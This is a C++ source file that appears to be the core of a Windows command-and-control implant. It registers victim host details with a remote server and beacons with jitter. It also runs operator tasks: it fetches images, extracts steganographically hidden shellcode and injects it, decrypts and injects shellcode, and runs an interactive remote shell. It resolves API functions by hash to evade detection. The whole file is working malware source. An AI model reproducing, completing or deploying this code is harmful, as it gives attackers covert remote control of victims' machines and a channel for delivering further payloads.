#include "agent.h"
#include "core/agent.h"
#include "AgentConfig.h"
#include "GetTargetInfo.h"
#include "network/network.h"
#include "Utils/Utils.hpp"
#include "execute/execute.h"
#include "execute/steganography.h"
#include "execute/shell.h"
#include "crypto/crypto.h"
#include "Utils/json.h"
#include "api_resolver/resolver.h"
#include "crt/mymemory.h"
#include "crt/Mystring.h"
#include "crt/vector.h"
#include "crt/MyWstring.h"
#include <windows.h>
#include <cstdio>

#define AGENT_DBG(fmt, ...) ((void)0)

static void DumpBufferHexAndAscii(const char* tag, const char* data, usize len) {
    (void)tag;
    (void)data;
    (void)len;
}

static long long UnixTimeNow() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER uli;
    uli.LowPart  = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    return (long long)(uli.QuadPart / 10000000ULL) - 11644473600LL;
}

static volatile LONG g_running = 1;

static inline void SetRunning(BOOL v) {
    InterlockedExchange(&g_running, v ? 1 : 0);
}

static inline BOOL IsRunning() {
    return InterlockedCompareExchange(&g_running, 0, 0) != 0;
}

static unsigned int g_seed = 0;

static inline int JitterRandom() {
    g_seed = g_seed * 1103515245u + 12345u;
    unsigned int r = (g_seed >> 16) & 0x7FFF;
    return (int)(r % 2001) - 1000;
}

static int ClampIntLocal(int v, int lo, int hi) {
    if (v < lo) return lo;
    if (v > hi) return hi;
    return v;
}

static void interruptibleSleep(int total_ms) {
    const int step = 100;
    int elapsed = 0;
    while (elapsed < total_ms && IsRunning()) {
        Sleep(step);
        elapsed += step;
    }
}

bool ReportResult(AgentConfig &cfg, const MyString &output);
static bool TaskHandler(AgentConfig &cfg, const Json &task);

MyString RegisterAgent(TargetInfo &info, AgentConfig &cfg) {
    AGENT_DBG("RegisterAgent: enter");
    Json j;
    j[MyString("action")] = MyString("register");
    j[MyString("id")]     = cfg.AgentID;
    j[MyString("ts")]     = UnixTimeNow();

    info = GetTargetInfo();

    j[MyString("UserName")]        = info.Username;
    j[MyString("ComputerName")]    = info.ComputerName;
    j[MyString("IsAdministrator")] = info.IsAdministrator;
    j[MyString("version")]         = info.WindowsVersion;

    MyString dump = j.dump();
    AGENT_DBG("RegisterAgent: json dump len=%llu", (unsigned long long)dump.size());
    DumpBufferHexAndAscii("RegisterAgent: plain dump", dump.c_str(), dump.size());

    MyString encrypted = EncryptBody(dump);
    AGENT_DBG("RegisterAgent: encrypted len=%llu, empty=%d",
              (unsigned long long)encrypted.size(), (int)encrypted.empty());
    DumpBufferHexAndAscii("RegisterAgent: encrypted b64", encrypted.c_str(), encrypted.size());

    MyString response  = HttpPost(cfg.HOST, cfg.RegisterEndpoint, encrypted, cfg.PORT, true);
    AGENT_DBG("RegisterAgent: response len=%llu, empty=%d",
              (unsigned long long)response.size(), (int)response.empty());
    DumpBufferHexAndAscii("RegisterAgent: raw response", response.c_str(), response.size());

    if (response.empty()) {
        AGENT_DBG("RegisterAgent: FAIL empty response");
        return MyString("");
    }

    try {
        MyString decrypted = DecryptBody(response);
        AGENT_DBG("RegisterAgent: decrypted len=%llu, empty=%d",
                  (unsigned long long)decrypted.size(), (int)decrypted.empty());
        DumpBufferHexAndAscii("RegisterAgent: decrypted response", decrypted.c_str(), decrypted.size());

        Json reply = Json::parse(decrypted);
        MyString status = reply.value(MyString("status"), MyString(""));
        AGENT_DBG("RegisterAgent: reply status='%s'", status.c_str() ? status.c_str() : "");

        if (status == MyString("ok")) {
            MyString id = reply.value(MyString("id"), cfg.AgentID);
            if (!id.empty()) {
                cfg.AgentID = id;
                AGENT_DBG("RegisterAgent: OK id='%s'", id.c_str() ? id.c_str() : "");
                return id;
            }
        }
    } catch (...) {
        AGENT_DBG("RegisterAgent: EXCEPTION in decrypt/parse");
    }

    AGENT_DBG("RegisterAgent: FAIL");
    return MyString("");
}

static bool TaskHandler(AgentConfig &cfg, const Json &task) {

        PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL,false);
        if(!k32) return false;
        pCreateThread         MyCreateThread         = (pCreateThread)        GetExportByHash(k32, H_CREATETHREAD);
        pWaitForSingleObject  MyWaitForSingleObject  = (pWaitForSingleObject) GetExportByHash(k32, H_WAITFORSINGLEOBJECT);
        pCloseHandle          MyCloseHandle          = (pCloseHandle)         GetExportByHash(k32, H_CLOSEHANDLE);


    if (task.contains(MyString("stage_url"))) {
        const Json& su = task[MyString("stage_url")];
        if (!su.is_object()) {
            ReportResult(cfg, MyString("stage_url: invalid format"));
            return false;
        }

        MyString url = su.value(MyString("url"), MyString(""));
        if (url.empty()) {
            ReportResult(cfg, MyString("stage_url: empty"));
            return false;
        }

        wchar_t wurl[512] = { 0 };
        for (usize i = 0; i < url.size() && i < 511; i++) {
            wurl[i] = (wchar_t)url[i];
        }

        ImageInfo img = GetImage(wurl);
        if (img.ImageBlob.empty()) {
            ReportResult(cfg, MyString("stage_url: download failed"));
            return false;
        }

        ImageInfo sc = ExtractShellCode(img.ImageBlob);
        if (sc.shellcode.empty()) {
            ReportResult(cfg, MyString("stage_url: no shellcode in image"));
            return false;
        }

        MyWString path1 =  cfg.pathToInject;
        ThreadConfig* tcfg1 = new ThreadConfig();
        tcfg1->shellcode = &sc.shellcode;
        tcfg1->targetPath = &path1;
        HANDLE h1 = MyCreateThread(nullptr, 0, PayloadThread, tcfg1, 0, nullptr);
        if(!h1){
            delete tcfg1;
            ReportResult(cfg, MyString("CreateThread failed"));
            return false;
        }
        MyCloseHandle(h1);
        ReportResult(cfg, MyString("stage_url: injected"));
        return true;
    }

    if (task.contains(MyString("shellcode"))) {
        const Json& sc = task[MyString("shellcode")];
        if (!sc.is_object()) {
            ReportResult(cfg, MyString("shellcode: invalid format"));
            return false;
        }

        MyString key_b64  = sc.value(MyString("key"),  MyString(""));
        MyString iv_b64   = sc.value(MyString("iv"),   MyString(""));
        MyString blob_b64 = sc.value(MyString("blob"), MyString(""));

        if (key_b64.empty() || iv_b64.empty() || blob_b64.empty()) {
            ReportResult(cfg, MyString("shellcode: missing fields"));
            return false;
        }

        Vector<BYTE> shellcode = decryptShellCode(key_b64, iv_b64, blob_b64);

        if (shellcode.empty()) {
            ReportResult(cfg, MyString("shellcode empty"));
            return false;
        }
 
        MyWString path = cfg.pathToInject;
        ThreadConfig* tcfg = new ThreadConfig();
        tcfg->shellcode = &shellcode;
        tcfg->targetPath = &path;
        HANDLE h = MyCreateThread(nullptr, 0, PayloadThread, tcfg, 0, nullptr);
        if(!h){
            delete tcfg;
            ReportResult(cfg, MyString("CreateThread failed"));
            return false;
        }
        MyCloseHandle(h);
        ReportResult(cfg, MyString("shellcode completed"));
        return true;
    }

     if (task.contains(MyString("shell"))) {
        const Json& sh = task[MyString("shell")];
        MyString action = sh.value(MyString("action"), MyString(""));
        MyString data   = sh.value(MyString("data"),   MyString(""));

        if (action == MyString("start")) {
            ReportResult(cfg, ShellStart() ? MyString("shell started")
                                           : MyString("shell start failed"));
            return true;
        }
        if (action == MyString("exec")) {
            // авто-старт, если шелл ещё не запущен
            if (!ShellIsRunning() && !ShellStart()) {
                ReportResult(cfg, MyString("shell start failed"));
                return true;
            }
            // команда + Enter. Вывод стримится через быстрый полл в BeaconLoop.
            MyString full = data;
            full.append("\r\n");
            if (!ShellWrite(full.c_str(), full.size())) {
                ReportResult(cfg, MyString("shell not running"));
            }
            return true;
        }
        if (action == MyString("read")) {
            MyString out;
            ShellRead(out);
            ReportResult(cfg, out);
            return true;
        }
        if (action == MyString("stop")) {
            ShellStop();
            ReportResult(cfg, MyString("shell stopped"));
            return true;
        }
        ReportResult(cfg, MyString("shell: unknown action"));
        return true;
    }

    return false;
}

bool sendBeacon(AgentConfig &cfg) {
    AGENT_DBG("sendBeacon: enter");
    Json j;
    j[MyString("action")] = MyString("beacon");
    j[MyString("id")]     = cfg.AgentID;
    j[MyString("ts")]     = UnixTimeNow();

    MyString dump = j.dump();
    AGENT_DBG("sendBeacon: json dump len=%llu", (unsigned long long)dump.size());
    DumpBufferHexAndAscii("sendBeacon: plain dump", dump.c_str(), dump.size());

    MyString encrypted = EncryptBody(dump);
    AGENT_DBG("sendBeacon: encrypted len=%llu, empty=%d",
              (unsigned long long)encrypted.size(), (int)encrypted.empty());
    DumpBufferHexAndAscii("sendBeacon: encrypted b64", encrypted.c_str(), encrypted.size());

    MyString response  = HttpPost(cfg.HOST, cfg.BeaconLoopEndpoint, encrypted, cfg.PORT, true);
    AGENT_DBG("sendBeacon: response len=%llu, empty=%d",
              (unsigned long long)response.size(), (int)response.empty());
    DumpBufferHexAndAscii("sendBeacon: raw response", response.c_str(), response.size());

    if (response.empty()) {
        AGENT_DBG("sendBeacon: FAIL empty response");
        return false;
    }

    MyString decrypted;
    try {
        decrypted = DecryptBody(response);
    } catch (...) {
        AGENT_DBG("sendBeacon: EXCEPTION in DecryptBody");
        return false;
    }
    AGENT_DBG("sendBeacon: decrypted len=%llu, empty=%d",
              (unsigned long long)decrypted.size(), (int)decrypted.empty());
    DumpBufferHexAndAscii("sendBeacon: decrypted response", decrypted.c_str(), decrypted.size());

    if (decrypted.empty()) {
        AGENT_DBG("sendBeacon: FAIL empty decrypted");
        return false;
    }

    try {
        Json reply = Json::parse(decrypted);
        MyString status = reply.value(MyString("status"), MyString(""));
        AGENT_DBG("sendBeacon: reply status='%s'", status.c_str() ? status.c_str() : "");

        if (reply.value(MyString("status"), MyString("")) == MyString("unknown")) {
            AGENT_DBG("sendBeacon: FAIL status unknown");
            return false;
        }

        if (reply.contains(MyString("tasks"))) {
            const Json& tasks = reply[MyString("tasks")];
            if (tasks.is_array()) {
                AGENT_DBG("sendBeacon: tasks count=%llu", (unsigned long long)tasks.elements.size());
                for (usize i = 0; i < tasks.elements.size(); ++i) {
                    TaskHandler(cfg, tasks.elements[i]);
                }
            }
        }

        AGENT_DBG("sendBeacon: OK");
        return true;
    } catch (...) {
        AGENT_DBG("sendBeacon: EXCEPTION in Json::parse");
        return false;
    }
}

bool ReportResult(AgentConfig &cfg, const MyString &output) {
    AGENT_DBG("ReportResult: enter output_len=%llu", (unsigned long long)output.size());
    Json j;
    j[MyString("action")] = MyString("result");
    j[MyString("id")]     = cfg.AgentID;
    j[MyString("ts")]     = UnixTimeNow();
    j[MyString("output")] = output;

    MyString encrypted;
    try {
        MyString dump = j.dump();
        AGENT_DBG("ReportResult: json dump len=%llu", (unsigned long long)dump.size());
        DumpBufferHexAndAscii("ReportResult: plain dump", dump.c_str(), dump.size());
        encrypted = EncryptBody(dump);
    } catch (...) {
        AGENT_DBG("ReportResult: EXCEPTION in EncryptBody");
        return false;
    }
    AGENT_DBG("ReportResult: encrypted len=%llu, empty=%d",
              (unsigned long long)encrypted.size(), (int)encrypted.empty());
    DumpBufferHexAndAscii("ReportResult: encrypted b64", encrypted.c_str(), encrypted.size());

    MyString response = HttpPost(cfg.HOST, cfg.ResultEndpoint, encrypted, cfg.PORT, true);
    AGENT_DBG("ReportResult: response len=%llu, empty=%d",
              (unsigned long long)response.size(), (int)response.empty());
    DumpBufferHexAndAscii("ReportResult: raw response", response.c_str(), response.size());
    if (response.empty()) {
        AGENT_DBG("ReportResult: FAIL empty response");
        return false;
    }

    MyString decrypted;
    try {
        decrypted = DecryptBody(response);
    } catch (...) {
        AGENT_DBG("ReportResult: EXCEPTION in DecryptBody");
        return false;
    }
    AGENT_DBG("ReportResult: decrypted len=%llu, empty=%d",
              (unsigned long long)decrypted.size(), (int)decrypted.empty());
    DumpBufferHexAndAscii("ReportResult: decrypted response", decrypted.c_str(), decrypted.size());

    try {
        Json reply = Json::parse(decrypted);
        MyString status = reply.value(MyString("status"), MyString(""));
        AGENT_DBG("ReportResult: reply status='%s'", status.c_str() ? status.c_str() : "");
        if (reply.value(MyString("status"), MyString("")) == MyString("ok")) {
            AGENT_DBG("ReportResult: OK");
            return true;
        }
    } catch (...) {
        AGENT_DBG("ReportResult: EXCEPTION in Json::parse");
    }

    AGENT_DBG("ReportResult: FAIL");
    return false;
}

void BeaconLoop(AgentConfig &cfg) {
    const int BASE_DELAY_MS = 5000;
    const int MAX_DELAY_MS  = 300000;
    int current_delay = BASE_DELAY_MS;

    g_seed = (unsigned int)GetTickCount64();

    while (IsRunning()) {
        bool ok = sendBeacon(cfg);

        if (ok) {
            current_delay = BASE_DELAY_MS;
        } else {
            current_delay = ClampIntLocal(current_delay * 2, BASE_DELAY_MS, MAX_DELAY_MS);
        }

        int jittered = current_delay + JitterRandom();
        if (jittered < 1000) jittered = 1000;

        // интерактивный шелл: когда процесс жив — стримим вывод и поллим быстро
        if (ShellIsRunning()) {
            MyString out;
            if (ShellRead(out)) {
                ReportResult(cfg, out);
            }
            interruptibleSleep(150);
            continue;
        }

        interruptibleSleep(jittered);
    }
}

void stopAgent() {
    SetRunning(FALSE);
}